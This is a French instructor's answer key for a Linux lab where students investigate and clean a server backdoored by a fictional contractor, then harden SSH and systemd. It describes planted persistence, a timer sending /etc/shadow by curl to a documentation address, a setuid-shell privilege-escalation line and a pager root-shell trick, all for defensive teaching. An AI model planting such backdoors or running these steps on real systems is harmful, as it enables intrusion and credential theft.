---
title: "TP 1 — Premier jour chez Valtorine · Corrigé"
sous-titre: "Corrigé formateur"
version: "1.1"
numerotation: false
---

::: attention
Document formateur : ne pas distribuer. Les **kits de rattrapage** de chaque phase, eux, se donnent au point de synchronisation suivant aux étudiants bloqués (ils perdent le jalon, pas la suite du TP).
:::

# Préparation des VM fournies

Les images `gw`, `srv`, `client` (Ubuntu Server 26.04 LTS, installation standard et non minimisée, 1 Go de mémoire) doivent être prêtes **avant le jour 1** (procédure scriptée : `vm/README.md`) :

- deux cartes : NAT (carte 1) et host-only `vboxnet0` (carte 2), adresses fixes par netplan : `gw` `.10`, `srv` `.20`, `client` `.30` ;
- compte partagé `valtorine` (mot de passe simple, membre de `sudo`), authentification SSH par mot de passe **active** (point de départ du TP), et quelques connexions récentes visibles dans `last` (se connecter plusieurs fois en `valtorine` avant l'export) ;
- **Ubuntu 26.04, testé sur l'image** (`vm/verifier-vm.sh`) : `sudo` est `sudo-rs` 0.2.13, qui lit bien `/etc/sudoers.d/` ; `visudo -c` et `sudo -l -U` fonctionnent. SSH est activé par socket (`ssh.socket`) : `systemctl reload ssh` suffit à appliquer un fichier de `sshd_config.d/` ;
- paquets présents : `openssh-server`, `python3`, `curl`, `unattended-upgrades`, `acl` ;
- `root` verrouillé (défaut Ubuntu) ;
- **traces du prestataire** : lancer `modules/linux1/vm/prepare-srv.sh` en root sur `srv`, juste avant l'export de l'image. Le script est rejouable et inoffensif hors du labo (adresses de documentation RFC 5737).

| Trace déposée | Emplacement | Trouvée en | Corrigée en |
|---|---|---|---|
| T1 · compte `support`, sudo sans mot de passe | `/etc/sudoers.d/99-support` | E1 | 1.3 |
| T2 · script root modifiable par tous (`0777`), lancé par cron | `/usr/local/bin/sauvegarde.sh`, `/etc/cron.d/sauvegarde` | E2 | 1.3 |
| T3 · notes avec le mot de passe de `support` | `/opt/presta/.notes-intervention.txt` | E3 | 1.3 (preuves) |
| T4 · ancien journal : attaque puis connexion réussie | `/var/log/presta/auth.log.1` | E4 | — |
| T5 · clé SSH du prestataire | `~valtorine` et `~root`, `.ssh/authorized_keys` | E3 → 2.5 | 2.5 |
| T6 · timer qui envoie `/etc/shadow` vers 203.0.113.50 | `sync-presta.timer` / `.service`, `/usr/local/sbin/sync-presta.sh` | E3 → E5 | 3.2 |
| T7 · `http.server` en root sur `/`, port 4444 | `presta-debug.service` | E3 → E5 | 3.2 |

# Phase 1 — État des lieux et enquête

## La fiche d'identité

- **Système** : Ubuntu 26.04.1 LTS, noyau `7.0.0-44-generic` sur l'image de départ (plus récent si les étudiants ont fait des mises à jour), nom d'hôte `srv`.
- **Stockage** : un disque, LVM (`ubuntu-vg/ubuntu-lv`) monté sur `/` ; place libre à relever.
- **Réseau** : `enp0s3` en NAT (`10.0.2.15`, route par défaut via `10.0.2.2`), `enp0s8` en `192.168.56.20/24`.
- **Services et ports** : `sshd` sur le port 22 ; **un processus Python en root sur le port 4444** (le service `presta-debug`, traité en phase 3) ; le timer `sync-presta` dans `systemctl list-timers`.
- **Comptes** : `valtorine` (partagé), `support` (le prestataire), et des connexions récentes en `valtorine` dans `last` : impossible de savoir **qui** se cache derrière. `valtorine` est aussi dans le groupe `adm` (premier compte créé à l'installation) : il lit les journaux de `/var/log` sans sudo.
- **Piège** : corriger tout de suite ce qu'on voit (le port 4444). L'état des lieux d'abord, les corrections ensuite.

## Réponses de l'enquête

- **E1** : le compte `support` est root à volonté **sans mot de passe** via `/etc/sudoers.d/99-support` (`support ALL=(ALL) NOPASSWD: ALL`), alors qu'il n'est pas dans le groupe `sudo` : on ne le voit pas avec `getent group sudo`.
- **E2** : `/usr/local/bin/sauvegarde.sh`, droits `0777`, lancé **en root** chaque nuit à 2h30 par `/etc/cron.d/sauvegarde`. N'importe quel utilisateur peut y ajouter une ligne (`cp /bin/bash /tmp/b; chmod u+s /tmp/b`, ou s'ajouter dans sudoers) : elle s'exécutera en root la nuit suivante. Escalade de privilèges classique.
- **E3** : `/opt/presta/.notes-intervention.txt`, lisible par tous. Quatre pistes : le mot de passe de `support` en clair, une clé SSH déposée chez `valtorine` et `root`, une « synchro » toutes les 10 minutes (`sync-presta`), un port de debug 4444.
- **E4** : `198.51.100.23`, **312 échecs**, puis `Accepted password for support from 198.51.100.23` le **19 octobre à 03:12:44**. Le compte `support` a été **compromis** (mot de passe faible et lisible par tous) : il faut considérer `srv` comme compromis, et non seulement mal configuré. Suivent `203.0.113.77` (95), `192.0.2.14` (41), `198.51.100.200` (12).

```bash
sudo grep 'Failed password' /var/log/presta/auth.log.1 | awk '{print $(NF-3)}' | sort | uniq -c | sort -rn | head -3
sudo grep Accepted /var/log/presta/auth.log.1 | grep 198.51.100.23
```

## Commandes pour trouver les traces

Toutes les commandes se lancent sur `srv`, en `valtorine` (qui a `sudo`).

**Fiche d'identité (1.1)**

```bash
cat /etc/os-release; uname -r; hostnamectl              # système, noyau, nom
lsblk; df -h /; sudo vgs                                # disques, place libre, LVM
ip -br address; ip route; resolvectl status             # réseau
systemctl list-units --type=service --state=running     # services actifs
systemctl list-timers --all                             # tâches planifiées systemd (→ sync-presta)
sudo ss -tlnp                                           # ports en écoute (→ 4444, python3, root)
last -n 20; who                                         # connexions récentes (→ toutes en valtorine)
getent passwd | awk -F: '$3 >= 1000 && $3 < 65534'      # comptes humains (→ valtorine, support)
```

**E1 · T1, le compte `support`**

```bash
getent group sudo                                       # support n'y est pas…
sudo ls -l /etc/sudoers.d/                              # … mais 99-support existe
sudo cat /etc/sudoers.d/99-support                      # support ALL=(ALL) NOPASSWD: ALL
sudo -l -U support                                      # ce que sudo lui accorde réellement
sudo chage -l support; getent passwd support            # état du compte
sudo cat /home/support/.bash_history                    # sudo -i, cat /etc/shadow, curl…, history -c
```

**E2 · T2, le script modifiable par tous**

```bash
sudo find / -xdev -type f -perm -o+w 2>/dev/null        # → /usr/local/bin/sauvegarde.sh
ls -l /usr/local/bin/sauvegarde.sh; cat /usr/local/bin/sauvegarde.sh
grep -r sauvegarde /etc/cron* /var/spool/cron 2>/dev/null   # → /etc/cron.d/sauvegarde, en root à 2h30
ls -l /var/backups/                                     # etc-2026-10-20.tar.gz en -rw-r--r--
tar -tzf /var/backups/etc-2026-10-20.tar.gz | grep shadow   # lisible par tous, /etc/shadow compris
```

**E3 · T3, les notes du prestataire**

```bash
ls -la /opt/presta/
find /opt -type f -name '.*'                            # → .notes-intervention.txt
cat /opt/presta/.notes-intervention.txt
# Variante « enquêteur » : tout ce qui a été modifié le jour de l'intervention
sudo find / -xdev -type f -newermt 2026-10-20 ! -newermt 2026-10-21 2>/dev/null
```

**E4 · T4, l'ancien journal** : voir les commandes ci-dessus.

**2.5 · T5, la clé du prestataire**

```bash
sudo find / -xdev -name authorized_keys -exec grep -H presta {} \;
# → /home/valtorine/.ssh/authorized_keys et /root/.ssh/authorized_keys
```

**E5 · T6 et T7, les unités du prestataire**

```bash
systemctl list-timers --all | grep -i presta            # sync-presta.timer, toutes les 10 min
systemctl cat sync-presta.timer sync-presta.service
cat /usr/local/sbin/sync-presta.sh                      # curl -F "f=@/etc/shadow" vers 203.0.113.50
journalctl -u sync-presta.service -n 5                  # il tourne bien
sudo ss -tlnp | grep 4444                               # python3, pid…
systemctl status <PID>                                  # → presta-debug.service
systemctl cat presta-debug.service                      # http.server 4444 --directory / , en root
curl -s http://127.0.0.1:4444/etc/shadow | head -2      # la preuve : /etc/shadow servi à tout le réseau
ls -lt /etc/systemd/system/ | head                      # unités ajoutées à la main
sudo tcpdump -ni enp0s3 host 203.0.113.50               # les tentatives d'envoi (patienter 10 min)
```

## Corrigé

```bash
# 1.3 — preuves, puis neutralisation (srv)
sudo mkdir -p /root/preuves
sudo cp -a /etc/sudoers.d/99-support /usr/local/bin/sauvegarde.sh /etc/cron.d/sauvegarde \
           /opt/presta/.notes-intervention.txt /root/preuves/
sudo rm /etc/sudoers.d/99-support
sudo usermod --lock --expiredate 1 support
sudo pkill -u support || true                  # coupe une éventuelle session en cours
sudo chown root:root /usr/local/bin/sauvegarde.sh
sudo chmod 0700 /usr/local/bin/sauvegarde.sh       # seul root (cron) le lit et l'exécute
sudo sed -i '2i umask 077' /usr/local/bin/sauvegarde.sh   # les prochaines archives : root seul
sudo chmod 0600 /var/backups/etc-*.tar.gz           # l'archive existante contient /etc/shadow
sudo chmod 0600 /opt/presta/.notes-intervention.txt

# 1.4 et 1.5 — srv et gw
sudo groupadd admins
sudo adduser alice && sudo adduser bob
sudo usermod -aG admins alice && sudo usermod -aG admins bob
sudo visudo -f /etc/sudoers.d/10-admins      # contenu : %admins ALL=(ALL:ALL) ALL

# 1.6 — srv
sudo useradd --system --home-dir /var/lib/controle --create-home \
     --shell /usr/sbin/nologin controle
sudo passwd -S root                           # doit afficher « L »
```

## Réponses attendues

- **Droits du script de sauvegarde** : l'exigence du TP (« modifiable seulement par root ») est remplie dès `0755`, mais le moindre privilège va plus loin. Le script n'est lancé que par root (cron) : `0700` suffit. `0755` laisse tout le monde le **lire** (chemins, méthode de sauvegarde, parfois des identifiants dans ce genre de script) et le lancer ; `0750` ne change rien de plus si le groupe est `root`, et ne se justifie qu'avec un groupe qui doit le lire (`root:admins`, mais les admins ont déjà `sudo`). Accepter `0755`, valoriser `0700` justifié. Même logique pour ce qu'il produit : sans `umask 077`, les archives de `/etc` sont lisibles par tous, `/etc/shadow` compris.
- **Verrouiller plutôt que supprimer** : supprimer efface les indices (fichiers du compte, `.bash_history`, propriétaire des fichiers créés) et peut laisser des fichiers orphelins dont l'UID sera réattribué à un futur compte. On neutralise d'abord, on enquête, on supprime ensuite.
- **`sudoers.d`** : un fichier par besoin, facile à ajouter ou retirer (et à automatiser), pas de conflit avec les mises à jour du paquet. C'est aussi là qu'un attaquant cache une règle : il faut toujours le relire. Une erreur de syntaxe dans un fichier sudoers **casse sudo entièrement** (« parse error ») : on peut perdre tout accès administrateur. `visudo` vérifie la syntaxe avant d'enregistrer (`visudo -c` pour tout revérifier).
- **`sudo-rs`** (`sudo --version` : `sudo-rs 0.2.13`) : mêmes commandes, même syntaxe des fichiers sudoers pour l'essentiel, mais écrit en Rust, donc à l'abri d'une famille de failles mémoire (débordements de tampon). Certaines options rares de l'ancien `sudo` ne sont pas reprises ; en cas de doute, l'ancien est disponible sous le nom `sudo.ws`. Pour l'administrateur, rien ne change au quotidien : on vérifie toujours `sudo -l`.
- **`su - controle` échoue** : le shell de connexion est `nologin`. **`sudo -u controle whoami` marche** : sudo exécute la commande directement, sans ouvrir de shell de connexion.
- **Pour aller plus loin** : l'historique de `support` montre `sudo -i`, `cat /etc/shadow`, le téléchargement d'un outil depuis `203.0.113.50`, puis `history -c` : une tentative d'effacer ses traces. `carol` lit les journaux via le groupe `systemd-journal`, pas via sudo : `journalctl` lancé en root ouvre un pager (`less`) depuis lequel `!sh` donne un shell root (voir GTFOBins).

## Pièges fréquents

- `getent group sudo` ne montre pas `support` : les étudiants concluent trop vite que personne d'autre n'est root.
- `find / -perm -o+w` sans `-type f` ni `-xdev` : des milliers de lignes (`/proc`, `/tmp`, liens symboliques).
- `awk '{print $11}'` : la position de l'IP change selon que l'utilisateur existe ou non (`for root` / `for invalid user admin`). D'où `$(NF-3)`, compté depuis la fin.
- Suppression directe (`rm`, `userdel -r`) sans copie dans `/root/preuves`.
- `useradd` sans `--create-home` : pas de `/var/lib/controle`, la phase 3 échoue.

## Kit de rattrapage

Le bloc « Corrigé » ci-dessus, et les réponses E1 à E4 lues en groupe au point de synchronisation.

# Phase 2 — Accès SSH

## Corrigé

```bash
# gw et srv : /etc/ssh/sshd_config.d/10-durcissement.conf
PermitRootLogin no
PasswordAuthentication no
KbdInteractiveAuthentication no
```

```bash
# srv uniquement : /etc/ssh/sshd_config.d/20-bastion.conf
AllowUsers *@192.168.56.10
```

```bash
sudo sshd -t && sudo systemctl reload ssh
```

```text
# ~/.ssh/config sur le poste
Host gw
    HostName 192.168.56.10
    User alice

Host srv
    HostName 192.168.56.20
    User alice
    ProxyJump gw
```

```bash
# 2.5 — clés du prestataire (srv)
sudo find / -xdev -name authorized_keys -exec grep -H presta {} \;
sudo cp /home/valtorine/.ssh/authorized_keys /root/preuves/authorized_keys.valtorine
sudo cp /root/.ssh/authorized_keys /root/preuves/authorized_keys.root
sudo sed -i '/presta@infogerance-express/d' /home/valtorine/.ssh/authorized_keys /root/.ssh/authorized_keys
```

```bash
# 2.6 — fermeture du compte partagé (gw et srv), après avoir vérifié alice
sudo gpasswd -d valtorine sudo
sudo usermod --lock --expiredate 1 valtorine
sudo chage -l valtorine
```

## Pour expliquer

### `KbdInteractiveAuthentication no` : pourquoi en plus de `PasswordAuthentication no` ?

SSH connaît plusieurs **méthodes d'authentification** ; `PasswordAuthentication` n'en ferme qu'une.

| Méthode | Principe | Directive |
|---|---|---|
| `publickey` | le client prouve qu'il détient la clé privée ; aucun secret ne transite | `PubkeyAuthentication` |
| `password` | le client envoie le mot de passe, le serveur le vérifie | `PasswordAuthentication` |
| `keyboard-interactive` | le serveur pose des **questions**, le client répond ; sous Ubuntu, les questions viennent de **PAM** | `KbdInteractiveAuthentication` (ancien nom : `ChallengeResponseAuthentication`) |

Sous Ubuntu, `UsePAM yes` est actif : la pile PAM de `sshd` demande… le mot de passe Unix. Avec `PasswordAuthentication no` mais `KbdInteractiveAuthentication yes`, le **mot de passe reste donc accepté**, par l'autre porte. Il faut fermer les deux.

- Ubuntu livre déjà `KbdInteractiveAuthentication no` dans `sshd_config` : la ligne est une ceinture de sécurité (un fichier ajouté plus tard pourrait la réactiver), et elle rend la politique explicite.
- Vérifier : `sudo sshd -T | grep -Ei 'passwordauth|kbdinteractive'` ; depuis le poste, `ssh -o PreferredAuthentications=keyboard-interactive,password alice@192.168.56.10` doit répondre `Permission denied (publickey)` : la liste entre parenthèses est celle des méthodes encore proposées.
- À quoi sert `keyboard-interactive` alors ? À la **double authentification** : code à usage unique (TOTP, via un module PAM) demandé **après** la clé, avec `AuthenticationMethods publickey,keyboard-interactive`. Piste « pour aller plus loin » sur le bastion.

### `ProxyJump` : relais ou double connexion ?

Les deux existent, et la différence est le cœur de la question de 2.3.

```text
REBOND MANUEL (à éviter) : deux sessions l'une après l'autre

  poste --- session SSH 1 ---> gw   (shell ouvert sur gw)
                               gw --- session SSH 2 ---> srv
                               ^ lancée depuis gw : clé ou agent sur gw,
                                 session 2 déchiffrée sur gw

PROXYJUMP (ssh srv) : deux connexions imbriquées, lancées du poste

  poste === SSH 1 (vers gw, pas de shell) ===> gw --- TCP ---> srv:22
  poste ======== SSH 2, chiffrée de bout en bout =========> srv
                 (transportée dans SSH 1 ; gw ne voit que du chiffré)
```

**Rebond manuel** : deux sessions **successives**. On ouvre un shell sur `gw`, et c'est **`gw`** qui lance le second `ssh`. Conséquences : il faut une clé **sur `gw`** (copiée, donc volable) ou `ForwardAgent` (l'agent du poste utilisable par root sur `gw`) ; la seconde session est déchiffrée **sur `gw`** (un root malveillant y voit tout, peut enregistrer les frappes).

**`ProxyJump`** : deux connexions **imbriquées**, toutes deux lancées **depuis le poste**.

1. Le poste ouvre une connexion SSH vers `gw` et s'y authentifie (clé d'`alice`, sur le poste).
2. Il ne demande **pas de shell** : il demande à `gw` d'ouvrir une connexion TCP vers `srv:22` et de la lui relayer (canal `direct-tcpip`, l'équivalent de `ssh -W srv:22 gw`).
3. Dans ce tuyau, le poste ouvre une **seconde connexion SSH complète, directement avec `srv`** : vérification de la clé d'hôte de `srv` (dans le `known_hosts` du **poste**), authentification d'`alice` (avec la clé du **poste**), chiffrement de bout en bout entre le poste et `srv`.

`gw` ne voit passer que des octets chiffrés qu'il ne peut pas lire : c'est un **relais**, pas une étape. La clé privée ne quitte jamais le poste. Il faut tout de même un compte sur `gw` (pour l'étape 1), et `gw` doit autoriser le relais (`AllowTcpForwarding`, actif par défaut).

**Mise en place, pas à pas** (sur le poste, en tant qu'`alice`) :

```bash
# 1. Une paire de clés sur le poste (une seule, voir plus bas), protégée par une phrase de passe
ssh-keygen -t ed25519 -C "alice@pme"

# 2. La clé publique dans le compte alice de gw ET de srv, AVANT la restriction au bastion (2.3)
ssh-copy-id -i ~/.ssh/id_ed25519.pub alice@192.168.56.10
ssh-copy-id -i ~/.ssh/id_ed25519.pub alice@192.168.56.20
#    Restriction déjà posée ? Copier vers srv en passant par gw :
ssh-copy-id -i ~/.ssh/id_ed25519.pub -o ProxyJump=alice@192.168.56.10 alice@192.168.56.20

# 3. Essai sans configuration : l'option -J fait le rebond
ssh -J alice@192.168.56.10 alice@192.168.56.20

# 4. Puis le ~/.ssh/config du corrigé (Host gw / Host srv avec ProxyJump gw), et simplement :
ssh gw
ssh srv
scp fichier.txt srv:/tmp/      # scp, rsync et sftp passent aussi par le bastion
```

```powershell
# Windows (PowerShell) : ssh-copy-id n'existe pas, -J et ProxyJump oui
Get-Content $env:USERPROFILE\.ssh\id_ed25519.pub | ssh alice@192.168.56.10 "umask 077; mkdir -p ~/.ssh; cat >> ~/.ssh/authorized_keys"
Get-Content $env:USERPROFILE\.ssh\id_ed25519.pub | ssh -J alice@192.168.56.10 alice@192.168.56.20 "umask 077; mkdir -p ~/.ssh; cat >> ~/.ssh/authorized_keys"
# le fichier de configuration : %USERPROFILE%\.ssh\config (sans extension)
```

À la première connexion à `srv` par le bastion, le poste demande de valider l'**empreinte de la clé d'hôte de `srv`** : c'est le poste qui vérifie `srv`, pas `gw` (preuve que la session est de bout en bout). Comparer avec `ssh-keygen -lf /etc/ssh/ssh_host_ed25519_key.pub` lu sur la console de `srv`.

**Une paire de clés ou deux ?** **Une seule paire par personne et par poste suffit.** Les deux authentifications (vers `gw`, puis vers `srv`) partent du **même poste** avec la **même clé privée** ; on installe la même clé **publique** dans `~alice/.ssh/authorized_keys` de `gw` et de `srv`. Une seconde paire « pour le bastion » n'apporterait rien, puisque les deux clés privées dormiraient sur le même poste.

- **Une clé par personne** : `bob` a sa propre paire. Jamais de clé partagée : ce serait recréer le compte `valtorine`.
- **Une clé par poste** : un administrateur qui travaille depuis deux machines a deux paires (une par machine), chacune déclarée sur les serveurs. Un portable perdu ? On retire **sa** clé publique des `authorized_keys`, l'autre poste continue de fonctionner.
- **Jamais la clé privée sur `gw`** : c'est tout l'intérêt de `ProxyJump`.
- À ne pas confondre avec les **clés d'hôte** : chaque serveur a sa propre paire (`/etc/ssh/ssh_host_*`), qui prouve son identité au client. La préparation des VM les a régénérées sur chaque clone pour que `gw` et `srv` ne partagent pas la même identité.

**Le montrer en séance** :

```bash
# sur srv : la connexion vient de gw (source TCP) — c'est ce que vérifie AllowUsers *@192.168.56.10
sudo journalctl -u ssh -n 5          # Accepted publickey for alice from 192.168.56.10 …
# sur gw, pendant la session : c'est sshd (le serveur) qui tient la connexion vers srv, pas un client ssh
sudo ss -tnp | grep ':22 '           # … 192.168.56.10:xxxxx → 192.168.56.20:22 users:(("sshd",…))
# sur le poste : le rebond est fait par le client
ssh -v srv 2>&1 | grep -i -E 'proxy|jump'
```

**Pour aller plus loin : un bastion qui ne relaie que vers les serveurs.** Dans un fichier de `sshd_config.d/` sur `gw` :

```text
AllowTcpForwarding local                         # relais sortants seulement (ProxyJump, -L), pas -R
PermitOpen 192.168.56.20:22 10.42.30.20:22       # et uniquement vers le SSH de srv (avant et après le TP2)
AllowAgentForwarding no
X11Forwarding no
```

Ne pas mettre `AllowTcpForwarding no` : `ProxyJump` cesse de fonctionner (piège ci-dessous). Le tunnel de 2.4 n'est pas concerné : `-L 8080:127.0.0.1:8080` est demandé à `srv`, pas à `gw`.

## Réponses attendues

- **Clés contre mots de passe (2.1)** : la clé protège contre la **force brute** et le dictionnaire (l'attaque de E4 : 312 essais, puis l'entrée avec un mot de passe faible), contre la réutilisation d'un mot de passe volé ailleurs, contre le mot de passe qui « circule par messagerie » et son hameçonnage : une clé ne se devine pas, et le serveur ne reçoit jamais le secret. Elle ne protège **pas** contre le vol de la clé privée (surtout sans phrase de passe), un poste client compromis, une clé déposée par un tiers (celle du prestataire, 2.5), ni une clé d'hôte acceptée sans vérification à la première connexion (homme du milieu).
- **Préfixe `10-`** : `sshd_config` inclut `sshd_config.d/*.conf` **en tête**, par ordre alphabétique, et pour la plupart des directives la première valeur lue l'emporte. Avec `10-durcissement.conf` (`no`) et `50-cloud-init.conf` (`yes`), `sshd -T` affiche `passwordauthentication no` : le `10-` est lu en premier. Un fichier nommé `durcissement.conf` ou `60-…` serait lu après le `50-` et ignoré. Sur les VM fournies, `sshd_config.d/` est livré vide (la préparation a retiré le `50-cloud-init.conf`) : d'où l'expérience demandée.
- **`reload` vs `restart`** : `reload` relit la configuration sans couper le service ; les sessions ouvertes restent dans tous les cas, mais un `restart` avec une configuration invalide arrête l'écoute : plus personne ne peut se reconnecter. D'où `sshd -t` d'abord.
- **`ProxyJump`** (détail dans « Pour expliquer » ci-dessus) : la clé privée ne quitte jamais le poste ; `gw` ne fait que relayer un flux chiffré de bout en bout. Copier la clé sur `gw` : compromettre `gw` = voler la clé. `ForwardAgent` : un root malveillant sur `gw` peut utiliser votre agent pour s'authentifier ailleurs tant que vous êtes connecté.
- **Tunnel** : le service n'écoute que sur `127.0.0.1` de `srv`. Seul quelqu'un qui peut ouvrir une session SSH sur `srv` (donc via le bastion, avec une clé autorisée) peut l'atteindre. Côté poste, le tunnel n'écoute aussi qu'en local.
- **Fermer `valtorine` ne suffit pas** : la clé est aussi chez `root`. `PermitRootLogin no` la rend inutilisable aujourd'hui, mais il suffirait qu'un futur administrateur réautorise root pour rouvrir l'accès : on retire la cause, pas seulement l'effet.
- **Verrouiller ne suffit pas** : `usermod --lock` bloque le mot de passe, pas une éventuelle clé SSH. C'est l'**expiration** du compte qui bloque toute connexion.

## Pièges fréquents

- Fichier nommé `durcissement.conf` ou `60-…` : lu après `50-cloud-init.conf`, mot de passe toujours accepté. Le vérifier avec `sshd -T`.
- `AllowUsers` posé sur `gw` par erreur : plus aucun accès depuis le poste.
- `AllowTcpForwarding no` ajouté sur `gw` « pour durcir » : `ProxyJump` ne fonctionne plus.
- Clé copiée sur `srv` **après** la restriction au bastion : passer par `ssh srv` (ProxyJump) pour la copier.
- `valtorine` verrouillé avant d'avoir testé `alice` : récupérer par la console VirtualBox.

## Kit de rattrapage

Les deux fichiers de `sshd_config.d/` et le `~/.ssh/config` ci-dessus. La génération et la copie de la clé restent à faire par l'étudiant (énoncé 2.1).

# Phase 3 — systemd

## Corrigé

```bash
# 3.2 — assainir (srv)
sudo cp -a /etc/systemd/system/sync-presta.service /etc/systemd/system/sync-presta.timer \
           /etc/systemd/system/presta-debug.service /usr/local/sbin/sync-presta.sh /root/preuves/
sudo systemctl disable --now sync-presta.timer presta-debug.service
sudo rm /etc/systemd/system/sync-presta.service /etc/systemd/system/sync-presta.timer \
        /etc/systemd/system/presta-debug.service /usr/local/sbin/sync-presta.sh
sudo systemctl daemon-reload
sudo ss -tlnp | grep 4444 || echo "port 4444 fermé"
systemctl list-timers --all | grep presta || echo "plus de timer du prestataire"
```

```ini
# /etc/systemd/system/pme-status.service
[Unit]
Description=Page d'état de la PME
After=network.target

[Service]
User=controle
Group=controle
ExecStart=/usr/bin/python3 -m http.server 8080 --bind 127.0.0.1 --directory /var/lib/controle/www
Restart=on-failure
RestartSec=2

# Durcissement (3.5)
NoNewPrivileges=yes
ProtectSystem=strict
ProtectHome=yes
PrivateTmp=yes
PrivateDevices=yes
ProtectKernelTunables=yes
ProtectKernelModules=yes
ProtectControlGroups=yes
RestrictAddressFamilies=AF_INET AF_INET6
CapabilityBoundingSet=

[Install]
WantedBy=multi-user.target
```

```bash
sudo systemctl daemon-reload
sudo systemctl enable --now pme-status
systemd-analyze security pme-status
```

## Réponses attendues

- **Emplacements** : unités des paquets dans `/usr/lib/systemd/system/` (écrasées aux mises à jour) ; unités et surcharges de l'administrateur dans `/etc/systemd/system/` (prioritaires, conservées). Pour modifier une unité fournie : `systemctl edit`.
- **E5** : `sync-presta.timer` lance toutes les 10 minutes `sync-presta.service`, qui exécute en root `/usr/local/sbin/sync-presta.sh` : envoi de `/etc/shadow` par `curl` vers `203.0.113.50`. `presta-debug.service` lance en root `python3 -m http.server 4444 --directory /` : **tout le système de fichiers** est servi sur toutes les interfaces, `/etc/shadow` compris.
- **Port 4444** : le bastion ne filtre que SSH ; rien n'empêche d'atteindre un autre port. Il manque un **filtrage réseau** (TP2, nftables puis pfSense).
- **Après la fuite de `/etc/shadow`** : considérer les mots de passe comme compromis (les empreintes peuvent être cassées hors ligne) : changer tous les mots de passe des comptes concernés, vérifier qu'aucun autre accès n'a été laissé (clés, crons, timers, services, comptes), et en entreprise déclarer l'incident (RSSI, éventuellement notification CNIL si des données personnelles sont touchées).
- **Comparaison avec `pme-status`** : root contre compte de service, toutes les interfaces contre `127.0.0.1`, `/` entier contre un seul répertoire.
- **Tentative refusée** : ligne du type `Connection closed by authenticating user alice 192.168.56.1 … [preauth]` dans `journalctl -u ssh`.
- **Résilience** : `Restart=on-failure` relance le service tué par un signal. En cas de plantage en boucle, `StartLimitIntervalSec` / `StartLimitBurst` (par défaut 5 démarrages en 10 s) font passer l'unité en échec : systemd arrête d'insister.
- **Durcissement**, pour chaque option : `NoNewPrivileges` empêche de gagner des privilèges (binaires setuid) ; `ProtectSystem=strict` rend le système de fichiers en lecture seule ; `ProtectHome` masque `/home` ; `PrivateTmp` donne un `/tmp` isolé ; `PrivateDevices` retire l'accès aux périphériques ; `ProtectKernel*` interdit de modifier le noyau ; `RestrictAddressFamilies` limite les sockets à IPv4/IPv6 ; `CapabilityBoundingSet=` retire toutes les capacités. Scénario : une faille dans le service ne doit donner qu'un accès minimal à la machine.

## Pièges fréquents

- `systemctl mask` sur une unité dont le fichier est dans `/etc/systemd/system/` : échec (« File … already exists »). On retire le fichier, ou on le déplace, puis `daemon-reload`.
- Arrêter `sync-presta.service` sans désactiver le **timer** : il relance le service 10 minutes plus tard.
- Oubli de `daemon-reload` après modification de l'unité.
- `ExecStart` avec un chemin relatif (`python3`) : systemd exige un chemin absolu sur les anciennes versions et c'est une bonne pratique partout.
- `ProtectSystem=strict` reporté sur `controle.service` (phase 4) sans `ReadWritePaths=/var/lib/controle/www` : le script ne peut plus écrire sa page.

## Kit de rattrapage

Le bloc « assainir » et l'unité `pme-status` ci-dessus, **sans** le bloc de durcissement (qu'ils font en 3.5).

# Phase 4 — Automatiser

## Corrigé

```bash
#!/usr/bin/env bash
# controle.sh — rapport d'état du serveur, publié par pme-status
set -euo pipefail

SORTIE=/var/lib/controle/www/index.html
SEUIL_DISQUE=80
alertes=0

verifier_disques() {
    echo "== Disques =="
    local cible taux
    while read -r cible taux; do
        taux=${taux%\%}
        if (( taux > SEUIL_DISQUE )); then
            echo "ALERTE ${cible} : ${taux} %"
            alertes=$((alertes + 1))
        else
            echo "ok     ${cible} : ${taux} %"
        fi
    done < <(df --output=target,pcent -x tmpfs -x devtmpfs -x squashfs | tail -n +2)
}

verifier_services() {
    echo "== Services en échec =="
    local echecs
    echecs=$(systemctl --failed --no-legend --plain | awk '{print $1}')
    if [[ -n $echecs ]]; then
        echo "ALERTE ${echecs//$'\n'/ }"
        alertes=$((alertes + 1))
    else
        echo "ok     aucun"
    fi
}

verifier_mises_a_jour() {
    echo "== Mises à jour =="
    echo "$(apt list --upgradable 2>/dev/null | grep -c upgradable || true) paquet(s) à mettre à jour"
}

verifier_ssh() {
    echo "== SSH, dernière heure =="
    local journal
    journal=$(journalctl -u ssh --since "1 hour ago" --no-pager -q)
    echo "acceptées : $(grep -c 'Accepted' <<<"$journal" || true)"
    echo "refusées  : $(grep -cE 'Failed|Invalid user|authenticating user' <<<"$journal" || true)"
}

{
    echo "<h1>État de $(hostname) — $(date '+%d/%m/%Y %H:%M')</h1><pre>"
    verifier_disques
    verifier_services
    verifier_mises_a_jour
    verifier_ssh
    echo "</pre><p>Alertes : ${alertes}</p>"
} > "${SORTIE}.tmp"
mv "${SORTIE}.tmp" "$SORTIE"

exit $(( alertes > 0 ))
```

```bash
sudo install -m 0755 controle.sh /usr/local/bin/controle.sh   # appartient à root
sudo usermod -aG systemd-journal controle                     # lecture du journal, rien de plus
```

```ini
# /etc/systemd/system/controle.service
[Unit]
Description=Rapport d'état du serveur

[Service]
Type=oneshot
User=controle
Group=controle
ExecStart=/usr/local/bin/controle.sh
SuccessExitStatus=1
```

```ini
# /etc/systemd/system/controle.timer
[Unit]
Description=Rapport d'état toutes les 15 minutes

[Timer]
OnCalendar=*:0/15
Persistent=true

[Install]
WantedBy=timers.target
```

```bash
sudo systemctl daemon-reload
sudo systemctl enable --now controle.timer
sudo systemctl start controle.service
```

## Réponses attendues

- **`set -euo pipefail`** : arrêt à la première erreur (`-e`), erreur sur variable non définie (`-u`), un pipeline échoue si l'une de ses commandes échoue (`pipefail`).
- **`.tmp` puis `mv`** : le renommage est atomique, le serveur web ne sert jamais une page à moitié écrite.
- **Code retour `1`** : `controle.service` passe en échec à chaque alerte, et le rapport suivant le liste dans les services en échec : l'alerte s'auto-entretient. Solutions : `SuccessExitStatus=1`, ou un script qui sort toujours en `0` et signale les alertes dans la page, ou `OnFailure=` vers une unité de notification.
- **Timer vs cron** : sortie dans le journal (`journalctl -u controle`), rattrapage des exécutions manquées (`Persistent=true`), visibilité (`systemctl list-timers`), dépendances et durcissement systemd, environnement maîtrisé, délai aléatoire possible (`RandomizedDelaySec`) pour ne pas déclencher tout le parc en même temps.
- **Timers des mises à jour** : `apt-daily.timer` (mise à jour des listes) et `apt-daily-upgrade.timer` (installation). Traces : `/var/log/unattended-upgrades/`, `/var/log/apt/history.log`, journal.
